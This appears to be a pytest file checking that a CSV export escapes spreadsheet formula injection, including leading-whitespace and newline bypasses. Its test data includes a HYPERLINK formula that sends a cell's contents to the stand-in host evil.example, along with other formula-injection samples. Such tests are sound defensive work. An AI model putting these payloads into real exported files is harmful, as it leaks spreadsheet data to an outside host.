"""Offline test for the ops example's CSV export."""

import csv

from report import safe_cell, write_csv


def test_text_from_documents_cannot_become_an_excel_formula(tmp_path):
    path = tmp_path / "records.csv"
    rows = [
        {"employee_name": '=HYPERLINK("http://evil.example/?x="&A1,"Ana")', "amount": -250},
        {"employee_name": "@SUM(A1:A9)", "amount": 4500},
        {"employee_name": "Ana Ferreira", "amount": 1.5},
    ]
    write_csv(path, rows, ["employee_name", "amount"])

    with path.open(encoding="utf-8-sig") as file:
        saved = list(csv.DictReader(file))
    assert saved[0]["employee_name"] == '\'=HYPERLINK("http://evil.example/?x="&A1,"Ana")'
    assert saved[1]["employee_name"] == "'@SUM(A1:A9)"
    assert saved[2]["employee_name"] == "Ana Ferreira"
    # Real numbers are not text from the sender, so they are written unchanged.
    assert [row["amount"] for row in saved] == ["-250", "4500", "1.5"]


def test_safe_cell_blocks_leading_whitespace_and_newline_formula_bypass():
    assert safe_cell(' =HYPERLINK("http://evil.example","Ana")') == (
        '\' =HYPERLINK("http://evil.example","Ana")'
    )
    assert safe_cell("\n=1+1") == "'\n=1+1"
    assert safe_cell("   +SUM(A1:A5)") == "'   +SUM(A1:A5)"
    assert safe_cell("\tplain text") == "'\tplain text"
    assert safe_cell("  Ana Ferreira") == "  Ana Ferreira"
    assert safe_cell(-250) == -250
